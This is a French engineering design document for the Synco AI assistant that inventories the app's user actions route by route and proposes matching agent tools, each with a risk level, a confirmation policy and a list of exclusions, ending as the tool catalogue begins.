# Synco AI — Catalogue des actions et des outils de l'agent (L14, PC53)

Statut : **proposition, à valider à la porte E**. Document de conception, sans code.
Rédigé le 2026-11-24 sur `syncoai/L14-catalogue` (base : `e06c176`, après L03j).

Sources lues : `src/routes/*.ts` (45 routeurs, 328 couples méthode–chemin relevés), `src/websocket/routes/*.ts`
(13 fichiers, une soixantaine d'évènements), `src/config/permissions.config.ts`, `src/services/ai/toolRegistry.ts`
(20 outils existants), `src/privacy/processors.ts`, côté app `services/fileActions.ts`, `assets/uploadFile.ts`,
`services/agent/*`, `services/AIService.ts` ; côté runtime `crates/worker/src/tools/mod.rs` ; spec
`synco_ai_runtime/docs/plan/` 06, 10, 12 (§2, §4, §11), 13.

## Sommaire

1. Conventions (catégories, risques, politiques, sensibilité)
2. Inventaire des actions utilisateur, par domaine
3. Catalogue d'outils proposé
4. Exclusions justifiées, une par une
5. Nouveaux types d'action du plan (`kind`) nécessaires
6. Stratégie de manifeste pour des centaines d'outils
7. Ressources riches en lecture (recherche transversale, contexte du dock)
8. Recherche en ligne : `web_search` et `web_fetch`
9. Découpage en lots L15, ordre et dépendances
10. Choix à soumettre à la porte E

---

## 1. Conventions

### 1.1 Catégorie d'exécution

| Catégorie | Qui exécute | Quand |
|---|---|---|
| `server` | l'API, par `execute` du registre, qui appelle **le même service que la route HTTP** | données lisibles par le serveur (chiffrées au repos par `@encrypted` Prisma, pas E2EE) : tâches, agenda, noms d'espaces et de salons, rôles, rapports… |
| `client` | l'appareil (app) ou le worker du runtime sous délégation (clés de **sa** conversation et de l'org) | contenu E2EE : messages, MP, fichiers (CDN chiffré), clés de salon |
| `agent` | le worker lui-même, sans effet sur l'org | `ask_question`, `send_file`, `propose_actions`, `find_tools`, `web_search`, `web_fetch` |

Règle inchangée (L14, §2 du lot) : **jamais de requête Prisma directe dans un outil**. Quand la logique vit
dans la route, le lot L15 du domaine l'extrait d'abord dans un service, sans changer la route (tests de
non-régression). Comptage `prisma.` par routeur : `spaces` 55, `support` 56, `roles` 43, `tasks` 30,
`orgs.users` 25, `threads` 15, `messages` 13, `categories` 12 ; `agenda` et `webhooks` sont déjà en service.

### 1.2 Niveaux de risque

| Code | Niveau | Exemples |
|---|---|---|
| **R0** | lecture | lister, lire, rechercher |
| **R1** | création | créer une tâche, un évènement, un salon |
| **R2** | modification | renommer, déplacer, réassigner |
| **R2p** | modification **personnelle** réversible (n'affecte que l'utilisateur) | marquer lu, ordre de ses tâches, rappel perso, sourdine, statut |
| **R3** | suppression, retrait, perte d'accès | supprimer, exclure un membre, quitter un espace |
| **R4** | action externe ou diffusion hors du cercle courant | e-mail, invitation, lien de partage, webhook sortant, URL externe lue par le serveur |
| **RP** | droits et accès | rôles, permissions d'espace, de dossier, de fichier, accès à un élément |

### 1.3 Politique de confirmation par défaut (D5, PC38, PC42)

- **R0, R2p → `auto`** (exécuté directement, carte repliée). `R2p` est `mutating: true` mais reçoit un
  défaut `auto` explicite dans le registre (champ `defaultPolicy`), car la règle « `ask` pour tout outil
  mutant » (12 §2) rendrait l'agent pénible pour des gestes sans effet sur les autres.
- **R1, R2 → `ask`** : passe par le plan d'action (PC38), précoché, « toujours accepter » permis
  (`tool_auto_accept`).
- **R3, R4, RP → `ask` + sensible** : passe par le plan, **non précoché, coché un par un** (C1 §3 règle 3),
  « toujours accepter » **jamais** permis (PC42), et jamais exécuté directement en mode autonome (12 §10 :
  les `ask` passent toujours par le plan).
- Exception : `web_search` et `web_fetch` sont R4 mais `auto`, car leur garde est ailleurs : politique d'org
  « Accès web » (§8.10), garde de fuite et règle de provenance qui les font passer en `ask` au cas par cas (§8.6, §8.7).
- L'org peut durcir n'importe quel outil (`toolPolicy[name]` → `ask` ou `deny`) ; elle ne peut pas
  assouplir un outil sensible en `auto` (refus à l'écriture de `toolPolicy`, à ajouter en L15-0).

### 1.4 Sensibilité : remplace la règle provisoire de 12 §4

12 §4 marque provisoirement sensibles les `server.call` dont l'outil s'appelle `delete_*` ou
`create_email_report`. L14 la remplace par un champ explicite du registre, `risk` ∈ `R0…RP`, et
`sensitive = risk ∈ {R3, R4, RP}`, exporté dans le manifeste (`GET /ai/tools`) et recontrôlé par l'app
(§5 règle 8) et par l'API au verrou `ask` (§8.4). Le nom de l'outil ne fait plus foi.

### 1.5 Nommage

`verbe_objet` en anglais, comme l'existant (`create_task`, `list_spaces`) ; les 20 noms existants sont
conservés (conversations et `toolPolicy` déjà enregistrés). Chaque outil porte un champ `domain`
(`tasks`, `agenda`, `spaces`, `threads`, `messages`, `files`, `members`, `notifications`, `reports`,
`support`, `search`, `web`, `agent`) qui sert au manifeste (§6).

---

## 2. Inventaire des actions utilisateur

Colonnes : **N** = nature (L lecture, C création, M modification, Mp modification personnelle, S suppression
ou retrait, X externe, P droits) ; **E2EE** = contenu chiffré de bout en bout touché ; **→** = outil proposé
(§3) ou exclusion (§4, `EX-n`) ou `tech.` (mécanique de transport, pas une action de l'utilisateur).
Les permissions viennent de `permissions.config.ts` ; `owner` = `perm.isOwner`.

### 2.1 Tâches et étiquettes (`routes/tasks.ts`, `services/tasksService.ts`)

| # | Action | Route | Permission | E2EE | N | → |
|---|---|---|---|---|---|---|
| T1 | Voir mes listes et tâches | `GET /:orgId/lists/me` | membre | non | L | `read_tasks` (existant) |
| T2 | Voir les listes d'un espace | `GET /:orgId/spaces/:spaceId/lists` | `READ` | non | L | `list_task_lists` |
| T3 | Voir les tâches archivées (moi, espace) | `GET /:orgId/archived/me`, `…/spaces/:spaceId/archived` | membre / `READ` | non | L | `list_archived_tasks` |
| T4 | Lire l'ordre de mes tâches | `GET /:orgId/task-order` | membre | non | L | `read_tasks` (champ) |
| T5 | Réordonner mes tâches | `PUT /:orgId/task-order` | membre | non | Mp | `reorder_my_tasks` |
| T6 | Lire une tâche | `GET /:orgId/tasks/:taskId` | `canAccessTaskScope` | non | L | `get_task` (existant) |
| T7 | Créer une liste | `POST /:orgId/lists` | `TASK_CREATE` | non | C | `create_task_list` |
| T8 | Modifier une liste | `PUT /:orgId/lists/:listId` | `canEditTodoList` | non | M | `update_task_list` |
| T9 | Supprimer une liste | `DELETE /:orgId/lists/:listId` | `canEditTodoList` | non | S | `delete_task_list` |
| T10 | Créer une tâche (libre ou dans une liste, sous-tâche) | `POST /:orgId/tasks`, `POST /:orgId/lists/:listId/tasks` | `TASK_CREATE`, `TASK_SUBTASK_*` | non | C | `create_task` (existant, étendu `listId`, `parentId`) |
| T11 | Modifier, assigner, changer le statut | `PUT /:orgId/tasks/:taskId` | `canEditTask` : `TASK_UPDATE_ALL/LOWER`, `TASK_STATUS_ALL/LOWER`, assigné | non | M | `update_task`, `complete_task` (existants) |
| T12 | Supprimer une tâche | `DELETE /:orgId/tasks/:taskId` | `TASK_DELETE_ALL/LOWER` | non | S | `delete_task` (existant) |
| T13 | Lister les étiquettes | `GET /:orgId/tags` | membre | non | L | `list_task_tags` |
| T14 | Créer, modifier, supprimer une étiquette | `POST/PUT/DELETE /:orgId/tags[/:tagId]` | `TASK_CREATE` / auteur | non | C/M/S | `create_task_tag`, `update_task_tag`, `delete_task_tag` |
| T15 | Joindre / détacher un fichier à une tâche | `POST/DELETE /:orgId/tasks/:taskId/files/:fileId` | édition de la tâche + accès au fichier | non (lien) | M | `attach_file_to_task`, `detach_file_from_task` |

### 2.2 Agenda (`routes/agenda.ts`, `calendarAccess.ts`, `externalCalendarConnections.ts`, `agendaFeed.ts`)

| # | Action | Route | Permission | E2EE | N | → |
|---|---|---|---|---|---|---|
| A1 | Lister les évènements (plage, agendas partagés) | `GET /:orgId/agenda/events` | membre, `calendarAccess` `READ` | non | L | `list_events` |
| A2 | Lire un évènement | `GET …/events/:eventId` | invité ou accès | non | L | `get_event` |
| A3 | Créer un évènement (invités, récurrence) | `POST …/events` | membre ; agenda d'autrui : `WRITE` | non | C | `create_event` |
| A4 | Modifier un évènement | `PATCH …/events/:eventId` | organisateur / `WRITE` | non | M | `update_event` |
| A5 | Supprimer un évènement | `DELETE …/events/:eventId` | organisateur / `WRITE` | non | S | `delete_event` |
| A6 | Modifier / supprimer une occurrence | `PATCH/DELETE …/occurrences/:occurrenceStartAt` | idem | non | M/S | `update_event_occurrence`, `delete_event_occurrence` |
| A7 | Ajouter / retirer un invité | `POST …/attendees`, `DELETE …/attendees/:userId` | organisateur | non | M | `add_event_attendees`, `remove_event_attendee` |
| A8 | Répondre à une invitation | `PATCH …/rsvp` | invité | non | M | `respond_to_event` |
| A9 | Ajouter / retirer un rappel | `POST …/reminders`, `DELETE …/reminders/:id` | invité | non | Mp | `add_event_reminder`, `delete_event_reminder` |
| A10 | Voir mes rappels | `GET …/reminders/me` | membre | non | L | `list_my_reminders` |
| A11 | Jeton de flux ICS (lire, régénérer, supprimer) | `…/feed-token[/regenerate]` | membre | non | X | **EX-9** |
| A12 | Flux ICS public | `GET /agenda-feed/:token` | jeton | non | — | `tech.` (pas un utilisateur) |
| A13 | Voir les partages d'agenda | `GET …/agenda/access` | membre | non | L | `list_calendar_access` |
| A14 | Demander l'accès à un agenda | `POST …/access/request` | membre | non | X | `request_calendar_access` |
| A15 | Partager son agenda avec quelqu'un | `POST …/access/invite` | membre | non | P | `share_my_calendar` |
| A16 | Accepter / refuser un partage | `PATCH …/access/:grantId/respond` | destinataire | non | P | `respond_calendar_access` |
| A17 | Couleur d'un agenda partagé | `PATCH …/access/:grantId/color` | destinataire | non | Mp | `set_calendar_color` |
| A18 | Retirer un partage | `DELETE …/access/:grantId` | une des parties | non | S | `revoke_calendar_access` |
| A19 | Voir les agendas externes connectés | `GET …/external/connections` | membre | non | L | `list_external_calendars` |
| A20 | Connecter Google Agenda (OAuth) | `POST …/external/google/auth-url` | membre | non | X | **EX-10** |
| A21 | Ajouter un agenda ICS par URL / changer l'URL | `POST …/external/ics/url`, `PATCH …/ics-url` | membre | non | X | `add_ics_calendar`, `update_ics_calendar_url` |
| A22 | Importer / remplacer un fichier ICS | `POST …/ics/upload`, `…/replace-file` | membre | non | C | **EX-11** |
| A23 | Resynchroniser un agenda externe | `POST …/connections/:id/sync` | propriétaire | non | Mp | `sync_external_calendar` |
| A24 | Déconnecter un agenda externe | `DELETE …/connections/:id` | propriétaire | non | S | `remove_external_calendar` |
| A25 | Rappels Google (webhook, callback OAuth) | `googleCalendarIntegration.ts` | machine | non | — | `tech.` |

### 2.3 Espaces (`routes/spaces.ts`, `services/spacesService.ts`, `routes/stats.ts`)

| # | Action | Route | Permission | E2EE | N | → |
|---|---|---|---|---|---|---|
| E1 | Lister les espaces de l'org | `GET /spaces/org/:orgId` | membre | non | L | `list_spaces` (existant) |
| E2 | Lire un espace (membres, réglages) | `GET /spaces/:spaceId` | `VIEW` | non | L | `get_space` |
| E3 | Créer un espace | `POST /spaces/org/:orgId` + `POST /:spaceId/key` | `SPACE_CREATE` | **clé d'espace** | C | `create_space` (existant ; clé : voir §5, `space.create`) |
| E4 | Modifier un espace (nom, logo, modules) | `PATCH /spaces/:spaceId` | `SPACE_MANAGE` | non | M | `update_space` (existant) |
| E5 | Ajouter des membres à un espace | `PATCH /:spaceId/members` + `POST /:spaceId/key/share` | `SPACE_MANAGE` | **clé d'espace scellée** | P | `add_space_members` (client, §5) |
| E6 | Retirer des membres d'un espace | `PATCH /:spaceId/members` | `SPACE_MANAGE` | rotation côté clients | P | `remove_space_members` |
| E7 | Quitter un espace | `POST /:spaceId/leave` | membre | non | S | `leave_space` |
| E8 | Supprimer un espace | `DELETE /:spaceId` | `SPACE_DELETE` | non | S | `delete_space` |
| E9 | Statistiques (portées, tâches, fichiers) | `GET /stats/scopes|tasks|files` | `ORG_STATS`, `SPACE_STATS`, `STATS_MEMBERS` | non | L | `get_stats` |
| E10 | Clés d'espace (lire, manquantes, partager, membres-clés) | `GET/POST /:spaceId/key*`, `/keys`, `/members-keys` | membre | **clés** | — | **EX-1** |

### 2.4 Catégories, salons, invitations de salon, accès aux éléments

| # | Action | Route | Permission | E2EE | N | → |
|---|---|---|---|---|---|---|
| S1 | Lister les catégories | `GET /categories/org/:orgId`, `/space/:spaceId` | membre / `VIEW` | non | L | `list_categories` |
| S2 | Créer une catégorie | `POST /categories/org|space/…` | `CATEGORY_MANAGE` | non | C | `create_category` (kind `category.create`) |
| S3 | Renommer, réordonner une catégorie | `PATCH /categories/:catId`, socket `update-category(ies)` | `CATEGORY_MANAGE` | non | M | `update_category` |
| S4 | Supprimer une catégorie | `DELETE /categories/:catId` | `CATEGORY_MANAGE` | non | S | `delete_category` |
| S5 | Lister les salons | `GET /threads/org/:orgId`, `/space/:spaceId` | membre | non | L | `list_threads` (existant) |
| S6 | Lire un salon (méta, accès) | `GET /threads/:threadId`, socket `get-thread-access` | accès | non | L | `get_thread` |
| S7 | Créer un salon (texte, vocal, privé) | `POST /threads/org|space/…` + clé | `THREAD_CREATE`, `THREAD_CREATE_PRIVATE` | **clé de salon** | C | `create_thread` (existant, kind `thread.create`) |
| S8 | Modifier un salon (nom, catégorie, privé, membres) | socket `thread:update` | `THREAD_MANAGE` | clé si ajout de membres | M/P | `update_thread` ; ajout de membres : `add_thread_members` (client, §5) |
| S9 | Supprimer un salon | `DELETE /threads/:threadId`, socket `thread:delete` | `THREAD_DELETE` | non | S | `delete_thread` |
| S10 | Amorcer le chiffrement d'un ancien salon | `POST /threads/:threadId/bootstrap-e2ee` | `THREAD_MANAGE` | **clés** | — | **EX-1** |
| S11 | Créer un lien d'invitation de salon | `POST /threads/:threadId/invites` | `SHARE` | non | X | `create_thread_invite` |
| S12 | Lister les invitations d'un salon / les miennes | `GET /:threadId/invites`, `/invites/me` | `SHARE` / membre | non | L | `list_thread_invites` |
| S13 | Révoquer une invitation | `DELETE /invites/:inviteId` | `SHARE` | non | S | `revoke_thread_invite` |
| S14 | Consulter / utiliser un code d'invitation | `GET /invites/:code`, `POST /invites/:code/join` | porteur | clés distribuées par d'autres | X | **EX-12** |
| S15 | Voir l'accès d'un élément (fichier, dossier, salon) | `GET /:orgId/:kind/:itemId/access` | `VIEW` | non | L | `get_item_access` |
| S16 | Régler l'accès d'un élément | `PUT /:orgId/:kind/:itemId/access` | `SPACE_PERMISSIONS` / `ORG_ROLES` | non | P | `set_item_access` |
| S17 | Données vocales du salon (`voc:*`), `join-space`, `join-thread` | socket | — | — | — | `tech.` |

### 2.5 Messages, réactions, mentions, MP (`messages.ts`, `reactions.ts`, `mentions.ts`, socket `thread.ts`, `dm.ts`)

| # | Action | Route | Permission | E2EE | N | → |
|---|---|---|---|---|---|---|
| M1 | Lire les messages d'un salon (pages) | `GET /messages/threads/:threadId`, socket `load-more` | `READ`, `requireThreadAccess` | **oui** | L | `read_thread_messages` (client) |
| M2 | Lire un message | `GET /messages/message/:messageId` | `READ` | **oui** | L | `get_message` (client) |
| M3 | Rechercher dans les messages | index local (`LocalSearchVectorDB`, `searchIndex.ts`) | `READ` | **oui** | L | `search_messages` (existant, client) |
| M4 | Envoyer un message (texte, pièces jointes, mentions, réponse) | `POST /messages`, socket `send-message` | `WRITE` | **oui** | C | `send_message` (client, kind `message.send`) |
| M5 | Modifier son message / ses pièces jointes | `PATCH /messages/message/:id`, socket `edit-message(-files)` | auteur | **oui** | M | `edit_message` (client, kind `message.edit`) |
| M6 | Supprimer un message | `DELETE /messages/message/:id`, socket `delete-message` | auteur ou `MESSAGE_DELETE` | non (suppression) | S | `delete_message` |
| M7 | Transférer un message | `GET /messages/transfer-origin` + envoi | `READ` source, `WRITE` cible | **oui** (rechiffré) | C | `forward_message` (client, kind `message.send` avec `forwardOf`) |
| M8 | Réagir / retirer une réaction / voir les réactions | `POST/DELETE/GET /messages/:id/reactions[/:emoji]` | `READ` | non | C/S/L | `add_reaction`, `remove_reaction`, `list_reactions` |
| M9 | Chercher un membre, fichier ou dossier à mentionner | `GET /mentions/search`, `/file/:id`, `/folder/:id`, `POST /resolve` | `READ` | non | L | `resolve_mentions` |
| M10 | Voir mes MP récents | `GET /users/me/dms/recent` | soi | non | L | `list_recent_dms` |
| M11 | Lire une conversation MP | socket `join-dm`, `load-more-dm` | participant | **oui (clé MP)** | L | `read_dm` (appareil seulement, §5 et EX-13) |
| M12 | Envoyer / modifier / supprimer un MP | socket `dm:send-message`, `dm:edit-message`, `dm:delete-message`, `edit-dm-message-files` | participant | **oui** | C/M/S | `send_dm`, `edit_dm`, `delete_dm` (appareil seulement) |
| M13 | Réagir à un MP | `POST/DELETE/GET /reactions/dm/:id/reactions` | participant | non | C/S/L | `add_reaction` (`target: dm`) |
| M14 | Indicateur de frappe, présence | socket `typing`, `dm:typing`, `presence:*` | — | — | — | `tech.` |
| M15 | Clés de salon et de MP (demander, distribuer) | socket `request-thread-keys`, `distribute-thread-keys`, `/dm-keys/:peerId/key` | — | **clés** | — | **EX-1** |
| M16 | Aperçu de lien | `GET /link-preview`, `/link-preview-image` | membre | non | L | **EX-14** (remplacé par `web_fetch`) |

### 2.6 Fichiers et dossiers (`spaces.ts` fichiers/dossiers, `orgs.ts`, `fileActions.ts`, CDN)

| # | Action | Route / service | Permission | E2EE | N | → |
|---|---|---|---|---|---|---|
| F1 | Lister les fichiers d'un espace | `GET /spaces/:spaceId/files` | `VIEW` | noms chiffrés au repos | L | `list_files` |
| F2 | Lister les dossiers | `GET /spaces/:spaceId/folders` | `VIEW` | non | L | `list_folders` |
| F3 | Messages qui citent un fichier | `GET /:spaceId/files/:fileId/messages` | `READ` | non | L | `list_file_references` |
| F4 | Fichiers de toute l'org (stockage) | `GET /orgs/:orgId/files` | `ORG_STORAGE` | non | L | `list_org_files` |
| F5 | Lire le contenu d'un fichier | CDN (`CdnDownload`) + clé de fichier | `READ` | **oui** | L | `read_file` (client ; runtime : relais CDN, §5) |
| F6 | Créer un dossier | `POST /:spaceId/folders` | `UPLOAD` / `FILE_ORGANIZE` | non | C | `create_folder` (existant, kind `folder.create`) |
| F7 | Renommer un dossier | `PATCH /:spaceId/folders/:folderId` | `FILE_ORGANIZE` | non | M | `rename_folder` |
| F8 | Déplacer dossiers / fichiers | `PATCH /:spaceId/folders/move`, `/files/move` | `FILE_ORGANIZE` | non | M | `move_folders`, `move_files` |
| F9 | Supprimer un dossier / un fichier | `DELETE /:spaceId/folders/:id`, `/files/:fileId` | `FILE_DELETE` | non | S | `delete_folder`, `delete_file` |
| F10 | Créer un fichier texte | `createTextFile` (CDN chiffré) | `UPLOAD` | **oui** | C | `create_file` (existant, kind `file.create_text`) |
| F11 | Modifier le contenu d'un fichier texte | `replaceFileContent` (`FileViewer.vue`) | `WRITE` | **oui** | M | `update_text_file` (client, kind `file.update_text`) |
| F12 | Téléverser un fichier binaire | `uploadFiles` (CDN) | `UPLOAD` | **oui** | C | **EX-15** (PC71) |
| F13 | Télécharger un fichier sur l'appareil | `CdnDownload` | `READ` | **oui** | L | **EX-16** (geste local) |
| F14 | Enregistrer un artefact dans un espace | 13 §8 | `UPLOAD` | **oui** | C | hors outil (action de l'utilisateur, 13 §8) |

### 2.7 Membres, rôles, permissions, organisation (`orgs.ts`, `orgs.users.ts`, `roles.ts`, `users.ts`)

| # | Action | Route | Permission | E2EE | N | → |
|---|---|---|---|---|---|---|
| G1 | Lister les membres | `GET /orgs-users/:orgId` | membre | non | L | `list_members` (existant) |
| G2 | Voir le profil d'un membre | `GET /users/:userId` | membre commun | non | L | `get_member` |
| G3 | Lire l'org | `GET /orgs/:orgId` | membre | non | L | `get_org` |
| G4 | Modifier l'org (nom, logo, description) | `PATCH /orgs/:orgId` | `ORG_GENERAL` | non | M | `update_org` |
| G5 | Activer / régler les statistiques | `PATCH /orgs/:orgId/stats` | `ORG_STATS` | non | M | `update_org_stats_settings` |
| G6 | Configuration de l'org (IA, modules, clés de fournisseurs) | `PATCH /orgs/:orgId` (`activeModules`, `aiConfig` ; L17-conf : la route réelle, `/config` règle le stockage) | `ORG_GENERAL`, + `ORG_AI` pour `aiConfig` et les clés | clés API | P | `read_org_settings` (R0) ; écriture par les kinds `org.settings.update`, `org.modules.update`, `org.ai.config.update`, `org.ai.key.set` (plan, ou `change_org_settings` hors runtime, RP, `device_only`), exécutés par l'appareil après validation (L17-conf, PC147-PC149 ; EX-5 levée) |
| G7 | Créer une org | `POST /orgs` | compte | non | C | **EX-6** |
| G8 | Supprimer l'org | `DELETE /orgs/:orgId` | `owner` | non | S | **EX-6** |
| G9 | Exclure un membre | `POST /orgs-users/:orgId/kick/:kickedId` | `ORG_MEMBERS`, `canActOnMember` | révocations, rotations | S | `remove_member` |
| G10 | Créer un lien d'invitation d'org | `POST /inviteLink/create` | `ORG_MEMBERS` | non | X | `create_org_invite_link` |
| G11 | Inviter par e-mail | `POST /inviteLink/email` | `ORG_MEMBERS` | non | X | `send_org_invite_email` |
| G12 | Lister / révoquer les liens d'invitation | `GET /inviteLink/:orgId`, `DELETE /inviteLink/:code` | `ORG_MEMBERS` | non | L/S | `list_org_invites`, `revoke_org_invite` |
| G13 | Vérifier / accepter une invitation d'org | `POST /inviteLink/check|accept` | porteur | non | X | **EX-12** |
| G14 | Changer le rôle principal d'un membre | `PATCH /:orgId/role/:memberId` | `ORG_ROLES`, `canActOnRole` | non | P | `set_member_role` |
| G15 | Lister les rôles, leurs membres | `GET /:orgId/roles`, `/roles/:id/members` | membre | non | L | `list_roles`, `list_role_members` |
| G16 | Créer / modifier / réordonner / supprimer un rôle | `POST/PATCH/PUT reorder/DELETE /:orgId/roles…` | `ORG_ROLES`, `canActOnRole` | non | P | `create_role`, `update_role`, `reorder_roles`, `delete_role` |
| G17 | Ajouter / retirer un membre d'un rôle | `POST/DELETE /roles/:roleId/members[/:memberId]` | `ORG_ROLES` | non | P | `add_role_member`, `remove_role_member` |
| G18 | Permissions d'espace, de dossier, de fichier (lire, écrire) | `GET/PUT /:orgId/spaces/:spaceId[/folders/:id]/permissions`, `/files/:id/permissions` | `SPACE_PERMISSIONS` | non | L/P | `get_permissions`, `set_permissions` |
| G19 | Mes permissions | `GET /:orgId/my-permissions` | membre | non | L | `get_my_permissions` |
| G20 | Données de l'org poussées (`update-org-data`), `join-org` | socket | — | — | — | `tech.` |

### 2.8 Notifications, statut, réglages personnels

| # | Action | Route | Permission | E2EE | N | → |
|---|---|---|---|---|---|---|
| N1 | Lister mes notifications, compteur | `GET /notifications`, socket `notification:get-unread-count` | soi | non | L | `list_notifications` |
| N2 | Marquer lu (une, toutes, par salon, MP, ticket) | `PATCH /:id/read`, `/read-all`, socket `notification:mark-read-by-*` | soi | non | Mp | `mark_notifications_read` |
| N3 | Supprimer une notification | `DELETE /notifications/:id` | soi | non | Mp | `dismiss_notification` |
| N4 | Sourdines (salon, espace) | `PUT /notifications/mutes` | soi | non | Mp | `set_mutes` |
| N5 | Se créer une notification (rappel à soi) | `POST /notifications` (`userId` = soi) | soi | non | Mp | `notify_me` |
| N6 | Jetons push des appareils | `POST/GET/DELETE /notifications/tokens` | soi | non | — | **EX-3** |
| N7 | Changer mon statut (en ligne, absent, ne pas déranger, message) | socket `update-status` | soi | non | Mp | `set_my_status` |
| N8 | Réglages et profil du compte (nom, e-mail, mot de passe, préférences, attributs) | `PATCH /users/me[/name|/email]`, `POST /me/password|settings|update-attr` | soi | non | M | **EX-2** |
| N9 | Mes organisations | `GET /users/me/organizations` | soi | non | L | `list_my_orgs` |

### 2.9 Rapports d'activité, webhooks (`activityReports.ts`, `webhooks.ts`)

| # | Action | Route | Permission | E2EE | N | → |
|---|---|---|---|---|---|---|
| R1 | Lister / lire mes rapports | `GET /activity-reports[/:id]` | auteur | non | L | `list_email_reports` (existant), `get_email_report` |
| R2 | Créer un rapport par e-mail | `POST /activity-reports` | membre (portées vérifiées) | non | X | `create_email_report` (existant) |
| R3 | Modifier un rapport (sections, destinataires, horaire) | `PUT /:id` | auteur | non | X | `update_email_report` |
| R4 | Activer / suspendre | `PATCH /:id/enabled` | auteur | non | M | `set_email_report_enabled` |
| R5 | Supprimer | `DELETE /:id` | auteur | non | S | `delete_email_report` |
| R6 | Aperçu | `POST /:id/preview` | auteur | non | L | `preview_email_report` |
| R7 | Envoi de test | `POST /:id/test` | auteur | non | X | `send_test_email_report` |
| W1 | Lister les webhooks (espace, org) | `GET /space/:spaceId/webhooks`, `/orgs/:orgId/webhooks` | `ORG_WEBHOOKS` / `SPACE_MANAGE` | non | L | `list_webhooks` |
| W2 | Lire un webhook, ses statistiques | `GET /webhooks/:id`, `/stats` | idem | **secret** masqué | L | `get_webhook` (sans secret ni URL signée) |
| W3 | Créer un webhook | `POST /space/:spaceId/webhooks` | idem | non | X | `create_webhook` |
| W4 | Modifier un webhook | `PUT /webhooks/:id` | idem | non | X | `update_webhook` |
| W5 | Supprimer un webhook | `DELETE /webhooks/:id` | idem | non | S | `delete_webhook` |
| W6 | Régénérer le secret | `POST /webhooks/:id/regenerate` | idem | **secret** | — | **EX-8** |
| W7 | Tester un webhook | `POST /webhooks/:id/test` | idem | non | X | `test_webhook` |
| W8 | Réception de webhook entrant | `webhookReception.ts` | machine | non | — | `tech.` |

### 2.10 Support (côté demandeur ; `support.ts`, socket `support.ts`)

| # | Action | Route | Permission | E2EE | N | → |
|---|---|---|---|---|---|---|
| U1 | Lister / lire mes tickets, leur fil | `GET /support/tickets[/:id[/events|/pinned-message]]`, socket `support:load-more` | demandeur | **oui** (clé du ticket) | L | `list_support_tickets`, `read_support_ticket` (client) |
| U2 | Ouvrir un ticket | `POST /support/tickets` | membre | **oui** | C | `create_support_ticket` (client, kind `support.create`) |
| U3 | Écrire / modifier / supprimer dans un ticket, réagir | socket `support:send-message|edit-message|delete-message|react` | demandeur | **oui** | C/M/S | `reply_support_ticket` (client, kind `support.reply`) ; modification et suppression : **EX-17** |
| U4 | Fermer / rouvrir mon ticket | `POST /tickets/:id/close|reopen` | demandeur | non | M | `close_support_ticket`, `reopen_support_ticket` |
| U5 | Côté modérateur (prise en charge, transfert, notes internes, étiquettes, clé de l'équipe) | `/staff/*`, `/claim`, `/transfer`, `/internal-key`, `/tags`, `/staff-key*` | `requireStaff` | **oui** | — | **EX-7** |

### 2.11 Synco AI lui-même, compte, clés, plateforme, appels

| # | Action | Route | E2EE | → |
|---|---|---|---|---|
| I1 | Conversations IA (lister, lire, renommer, supprimer), clé de conversation | `aiSessions.ts`, `aiSessionKey.ts`, `aiChat.ts` | **oui** | **EX-4** (mémoire inter-conversations : porte F) |
| I2 | Runtimes, délégations, tickets, montages, plans, artefacts | `aiRuntime*.ts` | **oui** | **EX-4** |
| I3 | Politiques d'org IA, adhésion au mode autonome et à l'accès web, fournisseurs personnels | `aiFeaturePolicies.ts`, `aiPersonalProviders.ts` | non | `read_org_settings` ; kinds `org.ai.policy.update`, `ai.self.opt_in`, `org.ai.personal_provider.block`, `personal_provider.upsert` / `.delete` / `.key.set` (plan ou `change_org_settings`), exécutés par l'appareil après validation, hausses de pouvoir en rouge (L17-conf, PC147 ; EX-4 levée pour cette ligne) |
| I4 | Proxy IA de l'app | `aiProxy.ts` | non | `tech.` |
| K1 | Initialiser / réinitialiser le E2EE, PIN (déverrouiller, migrer, réinitialiser), clés publiques et de signature | `users.ts /me/initE2EE|resetE2EE|pin/*|publicKey|signKey`, `e2eeV4.ts` (24 routes) | **clés** | **EX-1** |
| K2 | Supprimer mon compte | `DELETE /users/me` | — | **EX-2** |
| K3 | Ticket pair-à-pair | `GET /users/me/peer-ticket` | — | `tech.` |
| P1 | Administration de la plateforme, confidentialité, pierres tombales, système | `admin.ts`, `adminPrivacy.ts`, `privacyTombstones.ts`, `system.ts` | — | **EX-7** |
| P2 | Bannissement (plateforme, org) | `admin.ts`, `banService`, `orgBanService` | — | **EX-7** |
| V1 | Appels, réunions privées, vocal (jeton LiveKit, sonner, accepter) | `LiveKit.ts`, socket `call.ts`, `privateMeet.ts`, `dm:send-voice-invite` | média | **EX-18** |
| V2 | Couper le micro / déconnecter quelqu'un d'un salon vocal | `POST/DELETE /rooms/:threadId/participants/:identity[/mute]` | — | **EX-18** |
| D1 | Documentation embarquée (lister, lire, rechercher) | `DocumentationService.ts` (app) | non | `list_documentation`, `read_documentation`, `search_documentation` (existants, app seulement) |

---

## 3. Catalogue d'outils proposé

Notation des paramètres : schéma zod abrégé. `id` = `z.string().min(1).max(64)` ; `name` =
`z.string().min(1).max(255)` ; `?` = `.optional()` ; `date` = chaîne ISO 8601 validée par
`z.iso.datetime()` (**jamais** `z.date()`, qui fait lever `z.toJSONSchema` au chargement : piège noté en
tête de `toolRegistry.ts`) ; `page` = `{ cursor?: z.string().max(200), limit?: z.number().int().min(1).max(100) }`.
Toutes les lectures de liste sont paginées et bornées (100 éléments, 64 Kio de résultat au plus, 09 §4).

Politique : `auto`, `ask` (plan, précoché), `ask!` (plan, **sensible** : non précoché, jamais « toujours
accepter »). Exécutant pour `client` : **A** = appareil, **W** = worker du runtime sous délégation.

Les descriptions sont celles données au modèle (en français, comme l'existant), une phrase ; L15 peut les
préciser sans changer le sens. Les 20 outils existants sont marqués (ex.).

### 3.1 Agent et méta-outils (`domain: agent`)

| Outil | Cat. | Risque | Pol. | Paramètres | Service / exécution | Description |
|---|---|---|---|---|---|---|
| `ask_question` (ex.) | agent | R0 | interactif | inchangé | worker / app | Poser une question à l'utilisateur et attendre sa réponse. |
| `request_image_upload` (ex.) | client A | R0 | interactif | inchangé | app | Demander à l'utilisateur de choisir une image (logo…). |
| `send_file` | agent | R0 | `auto` (PC84) | 13 §2.1 | worker, 13 | Envoyer un fichier texte dans la conversation. |
| `propose_actions` | agent | — | — | 12 §3.1 | worker, 12 | Proposer un plan d'actions à valider (interne, mode plan). |
